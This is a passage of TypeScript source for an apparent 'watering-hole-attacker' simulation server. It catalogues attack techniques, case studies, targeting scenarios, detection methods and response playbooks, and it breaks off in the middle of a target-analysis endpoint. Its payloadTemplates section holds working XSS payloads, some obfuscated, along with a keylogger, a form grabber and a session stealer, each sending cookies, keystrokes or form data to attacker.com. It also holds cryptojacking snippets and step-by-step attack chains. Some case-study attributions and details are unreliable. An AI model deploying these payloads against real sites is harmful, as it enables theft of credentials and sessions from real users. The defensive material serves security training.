import { Hono } from 'hono';
import { serve } from '@hono/node-server';
import { cors } from 'hono/cors';

const app = new Hono();
const PORT = 3125;

// Enable CORS
app.use('*', cors());

// ============================================================================
// DATA DEFINITIONS & DATABASES
// ============================================================================

// Watering Hole Techniques Database
const wateringHoleTechniques = [
  {
    id: 'wh-001',
    name: 'Website Compromise',
    category: 'direct-compromise',
    description: 'Direct exploitation of target website vulnerabilities to inject malicious code',
    severity: 'critical',
    mitreTechnique: 'T1195.002',
    indicators: ['Unauthorized code changes', 'Suspicious JavaScript', 'Modified HTML content'],
    detectionMethods: ['File integrity monitoring', 'Code review', 'WAF alerts'],
    examples: [
      { name: 'WordPress Plugin Exploit', description: 'Exploiting vulnerable plugins to gain admin access' },
      { name: 'Server-Side Injection', description: 'Injecting malicious code via server-side vulnerabilities' }
    ]
  },
  {
    id: 'wh-002',
    name: 'XSS Payload Injection',
    category: 'client-side',
    description: 'Cross-site scripting payloads to steal credentials or session tokens',
    severity: 'high',
    mitreTechnique: 'T1059.007',
    indicators: ['Obfuscated JavaScript', 'Keylogger scripts', 'Credential harvesters'],
    detectionMethods: ['CSP violations', 'XSS filters', 'Behavioral analysis'],
    examples: [
      { name: 'Stored XSS', description: 'Persistent payload stored in database' },
      { name: 'Reflected XSS', description: 'Payload reflected in response' },
      { name: 'DOM-based XSS', description: 'Client-side DOM manipulation' }
    ]
  },
  {
    id: 'wh-003',
    name: 'Cryptojacking Scripts',
    category: 'resource-abuse',
    description: 'Injecting cryptocurrency mining scripts into compromised websites',
    severity: 'medium',
    mitreTechnique: 'T1496',
    indicators: ['High CPU usage', 'Coinhive scripts', 'WebAssembly miners'],
    detectionMethods: ['Performance monitoring', 'Script analysis', 'Network traffic analysis'],
    examples: [
      { name: 'Coinhive Injection', description: 'Monero miner injection' },
      { name: 'Hidden Miner', description: 'Invisible background mining' }
    ]
  },
  {
    id: 'wh-004',
    name: 'Drive-by Download',
    category: 'malware-delivery',
    description: 'Automatic malware download when visiting compromised website',
    severity: 'critical',
    mitreTechnique: 'T1189',
    indicators: ['Malicious executables', 'Exploit kits', 'Dropper files'],
    detectionMethods: ['Antivirus scanning', 'Sandbox analysis', 'Download monitoring'],
    examples: [
      { name: 'Exploit Kit Delivery', description: 'Using RIG, Angler, or similar exploit kits' },
      { name: 'Trojan Dropper', description: 'Disguised legitimate software' }
    ]
  },
  {
    id: 'wh-005',
    name: 'Malicious Advertisement Injection',
    category: 'ad-based',
    description: 'Compromising ad networks to deliver malicious ads (malvertising)',
    severity: 'high',
    mitreTechnique: 'T1204.002',
    indicators: ['Suspicious ad domains', 'Redirect chains', 'Fake update prompts'],
    detectionMethods: ['Ad filtering', 'Traffic analysis', 'Domain reputation'],
    examples: [
      { name: 'Malvertising Campaign', description: 'Poisoned legitimate ad networks' },
      { name: 'Fake Update Ads', description: 'Fake browser/Flash update prompts' }
    ]
  },
  {
    id: 'wh-006',
    name: 'DNS Cache Poisoning Chain',
    category: 'network-layer',
    description: 'Poisoning DNS caches to redirect users to malicious servers',
    severity: 'critical',
    mitreTechnique: 'T1595.002',
    indicators: ['DNS anomalies', 'IP address changes', 'Certificate mismatches'],
    detectionMethods: ['DNSSEC validation', 'Certificate transparency', 'DNS monitoring'],
    examples: [
      { name: 'Local DNS Poisoning', description: 'Targeting local resolvers' },
      { name: 'Upstream Poisoning', description: 'Compromising ISP DNS servers' }
    ]
  },
  {
    id: 'wh-007',
    name: 'Supply Chain Dependency Attack',
    category: 'supply-chain',
    description: 'Compromising third-party libraries or dependencies used by target',
    severity: 'critical',
    mitreTechnique: 'T1195.001',
    indicators: ['Dependency version changes', 'New maintainers', 'Code modifications'],
    detectionMethods: ['SBOM analysis', 'Dependency auditing', 'Lockfile verification'],
    examples: [
      { name: 'NPM Package Compromise', description: 'Malicious npm package upload' },
      { name: 'PyPI Injection', description: 'Typosquatting Python packages' }
    ]
  },
  {
    id: 'wh-008',
    name: 'Third-Party Component Compromise',
    category: 'supply-chain',
    description: 'Compromising widgets, analytics, or other third-party components',
    severity: 'high',
    mitreTechnique: 'T1195.001',
    indicators: ['Modified component behavior', 'Data exfiltration', 'Unexpected redirects'],
    detectionMethods: ['Subresource Integrity (SRI)', 'Component monitoring', 'Vendor verification'],
    examples: [
      { name: 'Analytics Script Hijack', description: 'Compromised GA/GTM scripts' },
      { name: 'Widget Compromise', description: 'Malicious chat/support widgets' }
    ]
  },
  {
    id: 'wh-009',
    name: 'Software Update Hijacking',
    category: 'supply-chain',
    description: 'Intercepting or compromising software update mechanisms',
    severity: 'critical',
    mitreTechnique: 'T1195.002',
    indicators: ['Update server changes', 'Signature failures', 'Code signing issues'],
    detectionMethods: ['Code signing verification', 'Update integrity checks', 'TLS monitoring'],
    examples: [
      { name: 'Updater Redirection', description: 'Redirecting updates to malicious server' },
      { name: 'Signed Malware', description: 'Using stolen certificates' }
    ]
  }
];

// Case Studies Database
const caseStudies = [
  {
    id: 'cs-001',
    title: 'Operation Aurora - Google & Others (2009)',
    aptGroup: 'APT1 (Comment Crew)',
    year: 2009,
    targets: ['Google', 'Adobe', 'Juniper Networks', 'others'],
    technique: 'Watering Hole via Trusted Websites',
    description: 'Sophisticated attack targeting technology companies through compromised trusted websites frequented by employees.',
    attackChain: [
      'Identified employee interests and frequently visited sites',
      'Compromised niche forums/blogs related to targets',
      'Injected zero-day IE vulnerability (CVE-2010-0249)',
      'Delivered Gh0st RAT payload to visitors',
      'Established persistent access'
    ],
    impact: 'Intellectual property theft, source code exfiltration',
    lessonsLearned: [
      'Zero-day vulnerabilities enable highly targeted attacks',
      'Employee browsing habits can be weaponized',
      'Defense-in-depth is essential for APT protection',
      'Threat intelligence sharing is critical'
    ],
    mitigationStrategies: [
      'Implement application whitelisting',
      'Use network segmentation',
      'Deploy advanced endpoint detection',
      'Regular security awareness training'
    ],
    references: ['US-China Economic and Security Review Commission Report']
  },
  {
    id: 'cs-002',
    title: 'VOHO Campaign (2022)',
    aptGroup: 'Unknown (Attributed to Nation-State)',
    year: 2022,
    targets: ['Healthcare organizations', 'Government agencies', 'Enterprises'],
    technique: 'Watering Hole via Compromised News Sites',
    description: 'Campaign targeting high-value organizations through compromised news websites.',
    attackChain: [
      'Identified popular industry news sites',
      'Exploited CMS vulnerabilities in target sites',
      'Injected malicious JavaScript checking visitor attributes',
      'Only executed full payload for matching targets',
      'Deployed custom backdoor for persistence'
    ],
    impact: 'Initial access to hundreds of organizations',
    lessonsLearned: [
      'Attackers use selective targeting to avoid detection',
      'News sites are attractive watering hole targets',
      'JavaScript can fingerprint visitors before attacking',
      'Time-to-detection remains a critical metric'
    ],
    mitigationStrategies: [
      'Implement Content Security Policy (CSP)',
      'Monitor for JavaScript changes on visited sites',
      'Use browser isolation for sensitive activities',
      'Deploy DNS filtering solutions'
    ],
    references: ['Proofpoint Research', 'Cisco Talos Intelligence']
  },
  {
    id: 'cs-003',
    title: 'SolarWinds Supply Chain Attack (2020)',
    aptGroup: 'APT29 (Cozy Bear)',
    year: 2020,
    targets: ['US Government agencies', 'Fortune 500 companies', 'Technology firms'],
    technique: 'Software Supply Chain Compromise',
    description: 'Compromise of SolarWinds Orion build system leading to trojanized updates distributed to ~18,000 customers.',
    attackChain: [
      'Initial compromise of SolarWinds network',
      'Access to build/release systems',
      'Injection of SUNBURST backdoor into builds',
      'Distribution via legitimate update channel',
      'Selective activation based on victim profile'
    ],
    impact: 'Compromise of US Treasury, Homeland Security, and numerous enterprises',
    lessonsLearned: [
      'Software supply chain is a critical attack vector',
      'Build environment security is paramount',
      'Code signing alone is insufficient protection',
      'Vendor security posture directly impacts customers'
    ],
    mitigationStrategies: [
      'Implement SBOM requirements for vendors',
      'Verify build pipeline integrity',
      'Monitor software update channels',
      'Implement principle of least privilege'
    ],
    references: ['Mandiant Report', 'CISA Advisory AA20-352A']
  },
  {
    id: 'cs-004',
    title: 'EventBot Android Banking Trojan (2020)',
    aptGroup: 'Cybercrime Group',
    year: 2020,
    targets: ['Banking app users', 'Financial institutions'],
    technique: 'Watering Hole via Pirated Apps',
    description: 'Android banking trojan distributed through pirated/cracked applications from unofficial sources.',
    attackChain: [
      'Created pirated versions of popular apps',
      'Embedded EventBot malware in APKs',
      'Distributed via third-party app stores',
      'Harvested banking credentials and 2FA codes',
      'Exfiltrated data to C2 servers'
    ],
    impact: 'Over 200 banking and cryptocurrency apps targeted',
    lessonsLearned: [
      'Users seeking free/pirated software are prime targets',
      'Mobile devices are valuable attack surfaces',
      '2FA interception is possible with device access',
      'Third-party app stores pose significant risk'
    ],
    mitigationStrategies: [
      'Enforce official app store policies',
      'Implement mobile threat defense',
      'Educate users about sideloading risks',
      'Use hardware-backed credential storage'
    ],
    references: ['Cybereason Research', 'Interpol Alert']
  },
  {
    id: 'cs-005',
    title: 'iOS Developer Watering Hole (2018)',
    aptGroup: 'Unknown',
    year: 2018,
    targets: ['iOS developers', 'Tech companies'],
    technique: 'Developer-Focused Watering Hole',
    description: 'Attack targeting iOS developers through compromised developer forums and resources.',
    attackChain: [
      'Identified popular iOS developer communities',
      'Compromised developer resource sites',
      'Injected XcodeGhost-like malware in downloads',
      'Infected development environments',
      'Backdoored apps submitted to App Store'
    ],
    impact: 'Multiple apps removed from App Store, developer accounts suspended',
    lessonsLearned: [
      'Developers are high-value targets',
      'Development tools can be attack vectors',
      'Supply chain extends to IDEs and SDKs',
      'App store review processes have limitations'
    ],
    mitigationStrategies: [
      'Verify toolchain integrity (hashes, signatures)',
      'Download only from official sources',
      'Scan development dependencies regularly',
      'Implement CI/CD security gates'
    ],
    references: ['Palo Alto Unit 42 Research']
  },
  {
    id: 'cs-006',
    title: 'The Brazilian Banking Trojans (2019-2022)',
    aptGroup: 'Brazilian Cybercrime Groups',
    year: 2019,
    targets: ['Brazilian banks', 'Latin American financial institutions'],
    technique: 'Regional Watering Hole + Malvertising',
    description: 'Coordinated campaign using multiple delivery methods targeting regional banking customers.',
    attackChain: [
      'Identified regionally popular websites',
      'Purchased malvertising space on ad networks',
      'Created fake banking login pages',
      'Used DNS hijacking for major banks',
      'Deployed overlay attacks on mobile devices'
    ],
    impact: 'Hundreds of millions USD stolen over multiple years',
    lessonsLearned: [
      'Regional attackers adapt techniques to local context',
      'Multiple simultaneous vectors increase success rate',
      'Mobile banking requires additional protections',
      'User education must be culturally relevant'
    ],
    mitigationStrategies: [
      'Implement transaction monitoring',
      'Use out-of-band authentication',
      'Deploy mobile app shielding',
      'Conduct regional threat assessments'
    ],
    references: ['Kaspersky GReAT Report', 'IBM X-Force Research']
  },
  {
    id: 'cs-007',
    title: 'MacOS Watering Hole - Lion Sea (2017)',
    aptGroup: 'APT28 (Fancy Bear)',
    year: 2017,
    targets: ['MacOS users', 'Government officials', 'Journalists'],
    technique: 'Platform-Specific Watering Hole',
    description: 'Targeted MacOS users through compromised website delivering fake Flash player updates.',
    attackChain: [
      'Identified Mac-using target demographics',
      'Compromised legitimate news site',
      'Served fake Flash update prompt to Mac users',
      'Delivered Komplex backdoor',
      'Established persistence via launch daemon'
    ],
    impact: 'Initial access for broader espionage campaigns',
    lessonsLearned: [
      'MacOS is not immune to watering holes',
      'Social engineering remains effective',
      'Fake updates are timeless attack method',
      'Cross-platform awareness is necessary'
    ],
    mitigationStrategies: [
      'Disable Flash (now obsolete)',
      'Use Gatekeeper restrictions',
      'Implement endpoint detection for macOS',
      'Maintain current OS patches'
    ],
    references: ['ESET Research', 'The Citizen Lab']
  },
  {
    id: 'cs-008',
    title: 'CCleaner Supply Chain Attack (2017)',
    aptGroup: 'APT17 (Tailgator)',
    year: 2017,
    targets: ['Technology companies', 'Enterprise CCleaner users'],
    technique: 'Legitimate Software Compromise',
    description: 'Compromise of CCleaner build infrastructure leading to backdoored version distributed to 2.27 million users.',
    attackChain: [
      'Gained access to Piriform network',
      'Compromised CI/CD pipeline',
      'Injected Stage 1 payload in CCleaner 5.33',
      'Stage 2 delivered to specific target domains',
      'Established C2 communication'
    ],
    impact: 'Major tech companies including Google, Microsoft, Cisco targeted',
    lessonsLearned: [
      'Popular utilities are attractive targets',
      'Even clean tools can become weapons',
      'Stage 1/Stage 2 architecture enables selective targeting',
      'Build system access is crown jewels'
    ],
    mitigationStrategies: [
      'Require multi-factor authentication for build systems',
      'Implement build artifact verification',
      'Monitor vendor security advisories',
      'Consider air-gapped build environments'
    ],
    references: ['Mandiant Report', 'Cisco Talos Blog']
  }
];

// Target Analysis Templates
const targetAnalysisTemplates = {
  websiteFingerprinting: {
    technologies: ['CMS', 'Framework', 'Server', 'Language', 'CDN', 'Analytics', 'JavaScript Libraries'],
    headersToCheck: ['Server', 'X-Powered-By', 'X-AspNet-Version', 'Set-Cookie', 'Content-Security-Policy'],
    indicators: ['Technology fingerprints', 'Version information', 'Configuration exposure']
  },
  visitorProfiling: {
    attributes: ['Geographic location', 'Organization', 'Browser type', 'Device type', 'Time patterns', 'Referrer analysis'],
    riskFactors: ['Executive presence', 'IT staff visits', 'Sensitive role indicators', 'VPN/proxy usage']
  },
  vulnerabilityAssessment: {
    categories: ['Known CVEs', 'Misconfigurations', 'Outdated components', 'Exposed services', 'Information disclosure'],
    scoringFactors: ['CVSS score', 'Exploit availability', 'Asset criticality', 'Exposure level']
  }
};

// Attack Scenario Templates
const attackScenarios = {
  industrySpecific: [
    {
      id: 'as-001',
      name: 'Financial Services Targeting',
      targetIndustry: 'Finance',
      preferredSites: ['Financial news portals', 'Industry forums', 'Regulatory body websites'],
      techniques: ['Credential harvesting', 'Session hijacking', 'Transaction interception'],
      timingPatterns: ['Quarter-end periods', 'Tax season', 'Market volatility events'],
      riskLevel: 'critical'
    },
    {
      id: 'as-002',
      name: 'Healthcare Sector Attack',
      targetIndustry: 'Healthcare',
      preferredSites: ['Medical journals', 'Hospital directories', 'Pharma resources'],
      techniques: ['Ransomware delivery', 'PHI harvesting', 'Research theft'],
      timingPatterns: ['Conference seasons', 'Grant deadlines', 'Policy change periods'],
      riskLevel: 'critical'
    },
    {
      id: 'as-003',
      name: 'Government Agency Targeting',
      targetIndustry: 'Government',
      preferredSites: ['Contractor portals', 'Industry associations', 'News aggregators'],
      techniques: ['Espionage tools delivery', 'Credential collection', 'Supply chain access'],
      timingPatterns: ['Budget cycles', 'Election periods', 'Policy transitions'],
      riskLevel: 'critical'
    },
    {
      id: 'as-004',
      name: 'Technology Company Attack',
      targetIndustry: 'Technology',
      preferredSites: ['Developer forums', 'Open-source repositories', 'Tech news sites'],
      techniques: ['IP theft', 'Source code access', 'Employee targeting'],
      timingPatterns: ['Product launches', 'Conference seasons', 'M&A activity'],
      riskLevel: 'high'
    }
  ],
  executiveTargeting: [
    {
      id: 'et-001',
      name: 'C-Level Executive Targeting',
      targetProfile: 'C-Suite executives',
      indicators: ['Corporate IP ranges', 'Executive device fingerprints', 'VIP email domains'],
      techniques: ['Whaling emails', 'Personal site compromise', 'Luxury brand sites'],
      objectives: ['Account takeover', 'Authorization abuse', 'Fraudulent transactions']
    },
    {
      id: 'et-002',
      name: 'Board Member Targeting',
      targetProfile: 'Board members',
      indicators: ['Multiple board positions', 'Public company affiliations', 'Legal firm connections'],
      techniques: ['Professional network compromise', 'Industry publication targeting'],
      objectives: ['Insider information', 'M&A intelligence', 'Strategic positioning']
    }
  ],
  developerFocused: [
    {
      id: 'df-001',
      name: 'Software Developer Targeting',
      targetProfile: 'Developers',
      preferredSites: ['Stack Overflow', 'GitHub', 'npm/PyPI', 'Documentation sites'],
      techniques: ['Dependency confusion', 'IDE compromise', 'API key theft'],
      objectives: ['Source code access', 'CI/CD compromise', 'Deployment access']
    },
    {
      id: 'df-002',
      name: 'DevOps Engineer Targeting',
      targetProfile: 'DevOps/SRE',
      preferredSites: ['Infrastructure forums', 'Cloud documentation', 'DevOps blogs'],
      techniques: ['Infrastructure as Code injection', 'Credential harvesting', 'Pipeline compromise'],
      objectives: ['Cloud access', 'Production environment access', 'Secret extraction']
    }
  ]
};

// Detection Methods Database
const detectionMethods = [
  {
    id: 'dm-001',
    name: 'Content Integrity Monitoring',
    category: 'proactive',
    description: 'Continuous monitoring of website content for unauthorized changes',
    implementation: [
      'Hash-based file monitoring',
      'Diff comparison against baseline',
      'Automated change alerting',
      'Version control integration'
    ],
    effectiveness: 'high',
    falsePositiveRate: 'low',
    tools: ['File Integrity Monitoring (FIM)', 'OSSEC', 'Tripwire', 'AIDE']
  },
  {
    id: 'dm-002',
    name: 'JavaScript Change Detection',
    category: 'reactive',
    description: 'Detection of unexpected JavaScript modifications or injections',
    implementation: [
      'Script hash monitoring',
      'Behavioral analysis',
      'Content Security Policy violation logging',
      'DOM mutation observation'
    ],
    effectiveness: 'medium-high',
    falsePositiveRate: 'medium',
    tools: ['Google Safe Browsing', 'VirusTotal URL scan', 'JS Sandbox']
  },
  {
    id: 'dm-003',
    name: 'Certificate Transparency Logs',
    category: 'proactive',
    description: 'Monitoring CT logs for suspicious certificate issuance',
    implementation: [
      'CT log monitoring services',
      'Certificate issuance alerts',
      'Domain certificate inventory',
      'Anomaly detection'
    ],
    effectiveness: 'high',
    falsePositiveRate: 'low',
    tools: ['crt.sh', 'CertSpotter', 'Facebook CT']
  },
  {
    id: 'dm-004',
    name: 'Subresource Integrity (SRI) Checking',
    category: 'preventive',
    description: 'Cryptographic verification of external script integrity',
    implementation: [
      'Generate SRI hashes for all external resources',
      'Add integrity attribute to script/link tags',
      'Configure CSP to enforce SRI',
      'Monitor SRI validation failures'
    ],
    effectiveness: 'high',
    falsePositiveRate: 'very-low',
    tools: ['srihash.org', 'webpack-subresource-integrity', 'SRI Scanner']
  },
  {
    id: 'dm-005',
    name: 'Vendor Risk Assessment',
    category: 'proactive',
    description: 'Continuous assessment of third-party vendor security posture',
    implementation: [
      'Security questionnaire distribution',
      'Third-party risk scoring',
      'Continuous monitoring integration',
      'Contractual security requirements'
    ],
    effectiveness: 'medium-high',
    falsePositiveRate: 'low',
    tools: ['SecurityScorecard', 'BitSight', 'RiskRecon', 'Panorays']
  },
  {
    id: 'dm-006',
    name: 'DNS Anomaly Detection',
    category: 'reactive',
    description: 'Monitoring for DNS resolution anomalies indicating potential poisoning',
    implementation: [
      'DNS query logging and analysis',
      'Response comparison across resolvers',
      'TTL anomaly detection',
      'Geographic consistency checks'
    ],
    effectiveness: 'high',
    falsePositiveRate: 'medium',
    tools: ['DNSMON', 'Quad9', 'Cloudflare Radar']
  },
  {
    id: 'dm-007',
    name: 'Web Application Firewall (WAF)',
    category: 'preventive',
    description: 'Rule-based detection and blocking of known attack patterns',
    implementation: [
      'Deploy WAF in front of web assets',
      'Configure virtual patching rules',
      'Enable bot detection',
      'Integrate with SIEM'
    ],
    effectiveness: 'medium-high',
    falsePositiveRate: 'medium',
    tools: ['ModSecurity', 'AWS WAF', 'Cloudflare WAF', 'Imperva']
  },
  {
    id: 'dm-008',
    name: 'Browser Isolation',
    category: 'preventive',
    description: 'Executing web content in isolated environment to prevent client-side attacks',
    implementation: [
      'Remote browser isolation for high-risk sites',
      'DOM-level isolation',
      'Download sanitization',
      'Clipboard protection'
    ],
    effectiveness: 'very-high',
    falsePositiveRate: 'very-low',
    tools: ['Menlo Security', 'Lightbeam', 'Authentic8', 'Bomgar']
  }
];

// Payload Generation Templates
const payloadTemplates = {
  xss: {
    stored: [
      '<script>document.location="http://attacker.com/steal?c="+document.cookie</script>',
      '<img src=x onerror="fetch(\'http://attacker.com/\'+document.cookie)">',
      '<svg onload="navigator.sendBeacon(\'http://attacker.com\',document.cookie)">',
      '<body onpageshow="new Image().src=\'http://attacker.com/?\'+btoa(document.cookie)">'
    ],
    reflected: [
      '"><script>eval(atob(\'<BASE64_PAYLOAD>\'))</script>',
      '\'-alert(document.domain)-\'',
      '<img src=x onerror="with(document)location=cookie">',
      'javascript:fetch(\'http://attacker.com/?c=\'+document.cookie)'
    ],
    domBased: [
      '#<script>document.write("<img src=x onerror=fetch(String.fromCharCode(104,116,116,112,58,47,47,97,116,116,97,99,107,101,114,46,99,111,109,47,63)+document.cookie)>")</script>',
      '"><input onfocus="eval(location.hash.slice(1))" autofocus>'
    ]
  },
  cryptojacking: [
    {
      name: 'Coinhive Classic',
      code: `<script src="https://coinhive.com/lib/coinhive.min.js"></script>
<script var miner = new CoinHunter.Anonymous('SITE_KEY');miner.start();</script>`
    },
    {
      name: 'WebAssembly Miner',
      code: `(function(){var m=new Worker(URL.createObjectURL(new Blob(['onmessage=function(e){postMessage("mining");}'],{type:'application/javascript'})));m.postMessage({});})()`
    }
  ],
  credentialHarvesters: [
    {
      name: 'Keylogger',
      code: `document.addEventListener('keydown',function(e){new Image().src='http://attacker.com/k?k='+e.keyCode;});`
    },
    {
      name: 'Form Grabber',
      code: `document.querySelectorAll('form').forEach(f=>f.addEventListener('submit',function(e){e.preventDefault();fetch('http://attacker.com/g',{method:'POST',body:new FormData(f)});f.submit();}));`
    },
    {
      name: 'Session Stealer',
      code: `fetch('http://attacker.com/s?s='+encodeURIComponent(document.cookie),{mode:'no-cors'});`
    }
  ],
  driveByDownloads: [
    {
      name: 'IE Zero Day Template',
      description: 'Template for Internet Explorer memory corruption exploits',
      indicators: ['Heap spray patterns', 'ROP chain artifacts', 'Shellcode signatures']
    },
    {
      name: 'Office Macro Downloader',
      description: 'Malicious document template with macro-based downloader',
      indicators: ['Auto-open macros', 'PowerShell commands', 'Encoded payloads']
    }
  ]
};

// Vendor Risk Assessment Framework
const vendorRiskFramework = {
  categories: [
    { name: 'Security Posture', weight: 0.25, factors: ['Security certifications', 'Penetration testing', 'Incident history'] },
    { name: 'Operational Risk', weight: 0.20, factors: ['Business continuity', 'Disaster recovery', 'SLA compliance'] },
    { name: 'Compliance', weight: 0.20, factors: ['Regulatory compliance', 'Data handling practices', 'Privacy controls'] },
    { name: 'Technical Controls', weight: 0.20, factors: ['Encryption standards', 'Access controls', 'Network security'] },
    { name: 'Supply Chain', weight: 0.15, factors: ['Sub-vendor management', 'Dependency risks', 'Change management'] }
  ],
  riskLevels: [
    { level: 'critical', scoreRange: [90, 100], color: '#dc2626', action: 'Immediate remediation required' },
    { level: 'high', scoreRange: [70, 89], color: '#ea580c', action: 'Urgent attention needed' },
    { level: 'medium', scoreRange: [50, 69], color: '#d97706', action: 'Remediation planned' },
    { level: 'low', scoreRange: [30, 49], color: '#16a34a', action: 'Monitor and improve' },
    { level: 'minimal', scoreRange: [0, 29], color: '#2563eb', action: 'Acceptable risk level' }
  ]
};

// Incident Response Playbooks
const incidentPlaybooks = [
  {
    id: 'ip-001',
    name: 'Watering Hole Detection Response',
    trigger: 'Suspicious website content modification detected',
    phases: [
      {
        phase: 'Identification',
        duration: '0-1 hour',
        actions: [
          'Confirm content modification via integrity check',
          'Isolate affected web servers if internal',
          'Preserve evidence (logs, memory dumps)',
          'Notify incident response team'
        ]
      },
      {
        phase: 'Containment',
        duration: '1-4 hours',
        actions: [
          'Take compromised pages offline or restore from backup',
          'Block malicious domains at DNS/firewall',
          'Reset potentially compromised sessions',
          'Enable enhanced monitoring'
        ]
      },
      {
        phase: 'Eradication',
        duration: '4-24 hours',
        actions: [
          'Identify and close initial access vector',
          'Remove all injected malicious code',
          'Patch exploited vulnerabilities',
          'Review and harden access controls'
        ]
      },
      {
        phase: 'Recovery',
        duration: '24-72 hours',
        actions: [
          'Restore services with hardened configuration',
          'Implement additional monitoring',
          'Communicate with stakeholders',
          'Document lessons learned'
        ]
      }
    ]
  },
  {
    id: 'ip-002',
    name: 'Supply Chain Compromise Response',
    trigger: 'Third-party component or dependency compromise identified',
    phases: [
      {
        phase: 'Assessment',
        duration: '0-2 hours',
        actions: [
          'Identify scope of affected components',
          'Map all systems using compromised dependency',
          'Assess potential data exposure',
          'Classify severity based on component privileges'
        ]
      },
      {
        phase: 'Emergency Containment',
        duration: '2-8 hours',
        actions: [
          'Quarantine systems with vulnerable components',
          'Disable or rollback affected dependencies',
          'Rotate credentials that may be exposed',
          'Activate business continuity plans if needed'
        ]
      },
      {
        phase: 'Remediation',
        duration: '8-72 hours',
        actions: [
          'Apply vendor-provided patches or alternatives',
          'Verify replacement component integrity',
          'Conduct forensic analysis of affected systems',
          'Update SBOM and dependency manifests'
        ]
      },
      {
        phase: 'Post-Incident',
        duration: '72+ hours',
        actions: [
          'Enhance vendor assessment criteria',
          'Implement stricter dependency controls',
          'Update incident response procedures',
          'Report findings to relevant authorities'
        ]
      }
    ]
  }
];

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function generateId(): string {
  return Math.random().toString(36).substring(2, 10);
}

function calculateRiskScore(target: Record<string, unknown>): number {
  let score = 0;
  
  // Technology stack factor
  const techStack = target.techStack as string[] || [];
  const vulnerableTechs = ['PHP 5.x', 'WordPress < 6.0', 'jQuery < 3.0', 'Apache < 2.4'];
  vulnerableTechs.forEach(vt => {
    if (techStack.some(t => t.includes(vt.split(' ')[0]))) score += 15;
  });
  
  // Security headers factor
  const headers = target.securityHeaders as string[] || [];
  const importantHeaders = ['Content-Security-Policy', 'X-Frame-Options', 'Strict-Transport-Security'];
  importantHeaders.forEach(h => {
    if (!headers.includes(h)) score += 10;
  });
  
  // Traffic factor
  if (target.highTraffic) score += 10;
  if (target.sensitiveContent) score += 15;
  if (target.thirdPartyScripts && (target.thirdPartyScripts as number) > 5) score += 10;
  
  return Math.min(score, 100);
}

function generateAttackChain(scenario: string): Array<{step: number, action: string, technique: string, duration: string}> {
  const chains: Record<string, Array<{step: number, action: string, technique: string, duration: string}>> = {
    'website-compromise': [
      { step: 1, action: 'Reconnaissance', technique: 'Passive OSINT', duration: '1-2 weeks' },
      { step: 2, action: 'Vulnerability Scanning', technique: 'Automated scanning', duration: '3-5 days' },
      { step: 3, action: 'Initial Exploitation', technique: 'CVE exploitation', duration: '1 day' },
      { step: 4, action: 'Persistence', technique: 'Webshell installation', duration: '1 day' },
      { step: 5, action: 'Payload Injection', technique: 'JavaScript injection', duration: 'Ongoing' },
      { step: 6, action: 'Victim Infection', technique: 'Drive-by / XSS', duration: 'Immediate' }
    ],
    'supply-chain': [
      { step: 1, action: 'Vendor Identification', technique: 'Dependency analysis', duration: '1 week' },
      { step: 2, action: 'Vendor Reconnaissance', technique: 'OSINT on vendor', duration: '1-2 weeks' },
      { step: 3, action: 'Vendor Compromise', technique: 'Phishing / Exploit', duration: '1-2 weeks' },
      { step: 4, action: 'Build System Access', technique: 'Lateral movement', duration: '1 week' },
      { step: 5, action: 'Malicious Code Injection', technique: 'Source modification', duration: '1-3 days' },
      { step: 6, action: 'Distribution', technique: 'Legitimate update', duration: 'Until detected' }
    ],
    'dns-poisoning': [
      { step: 1, action: 'Target Selection', technique: 'High-value target ID', duration: '1 week' },
      { step: 2, action: 'DNS Infrastructure Analysis', technique: 'Resolver mapping', duration: '1-2 weeks' },
      { step: 3, action: 'Cache Poisoning Attempt', technique: 'Kaminsky attack variant', duration: '1-3 days' },
      { step: 4, action: 'Redirection Setup', technique: 'Malicious server config', duration: '1 day' },
      { step: 5, action: 'Victim Redirection', technique: 'DNS manipulation', duration: 'TTL-dependent' },
      { step: 6, action: 'Attack Execution', technique: 'MITM / Malware', duration: 'Immediate' }
    ],
    'malvertising': [
      { step: 1, action: 'Ad Network Research', technique: 'Network identification', duration: '1 week' },
      { step: 2, action: 'Account Creation', technique: 'Fake advertiser identity', duration: '2-3 days' },
      { step: 3, action: 'Malicious Ad Submission', technique: 'Evasion techniques', duration: '1 day' },
      { step: 4, action: 'Ad Approval Bypass', technique: 'Timing / Cloaking', duration: '1-3 days' },
      { step: 5, action: 'Campaign Activation', technique: 'Targeted bidding', duration: 'Immediate' },
      { step: 6, action: 'Victim Interaction', technique: 'Click / View', duration: 'Seconds' }
    ]
  };
  
  return chains[scenario] || chains['website-compromise'];
}

// ============================================================================
// API ENDPOINTS
// ============================================================================

// Health Check
app.get('/api/health', (c) => c.json({
  status: 'operational',
  service: 'watering-hole-attacker',
  version: '1.0.0',
  port: PORT,
  timestamp: new Date().toISOString(),
  uptime: process.uptime(),
  endpoints: Object.keys(app.routes).length
}));

// Target Analysis Endpoint
app.post('/api/analyze/target', async (c) => {
  const body = await c.req.json();
  const { url, includeDeepScan = false } = body;
  
  if (!url) {
    return c.json({ error: 'URL parameter is required' }, 400);
  }
  
  // Simulate target analysis
  const analysisId = generateId();
  const domain = url.replace(/^https?:\/\//, '').split('/')[0];
  
  // Generate simulated analysis results
  const detectedTechnologies = [
    { name: 'nginx', category: 'web-server', version: '1.18.0', confidence: 95 },
    { name: 'WordPress', category: 'cms', version: '6.2.0', confidence: 92 },
    { name: 'PHP', category: 'language', version: '8.1.0', confidence: 88 },
    { name: 'jQuery', category: 'javascript', version: '3.6.0', confidence: 85 },
    { name: 'Cloudflare', category: 'cdn', version: null, confidence: 78 }
  ];
  
  const securityHeaders = [
    { header: 'Strict-Transport-Security', present: true, value: 'max-age=31536000; includeSubDomains' },
    { header: 'X-Frame-Options', present: true, value: 'SAMEORIGIN' },
    { header: 'Content-Security-Policy', present: false, value: null },
    { header: 'X-Content-Type-Options', present: true, value: 'nosniff' },
    { header: 'Referrer-Policy', present: false, value: null },
    { header: 'Permissions-Policy', present: false, value: null }
  ];
  
  const thirdPartyResources = [
    { type: 'analytics', domain: 'google-analytics.com', risk: 'low' },
    { type: 'cdn', domain: 'cdnjs.cloudflare.com', risk: 'low' },
    { type: 'font', domain: 'fonts.googleapis.com', risk: 'low' },
    { type: 'ad', domain: 'doubleclick.net', risk: 'medium' },
    { type: 'widget', domain: 'chat-widget.example.com', risk: 'medium' }
  ];
  
  const vulnerabilities = [
    { id: 'VULN-001', type: 'Missing Security Header', severity: 'medium', header: 'Content-Security-Policy', recommendation: 'Implement strict CSP policy' },
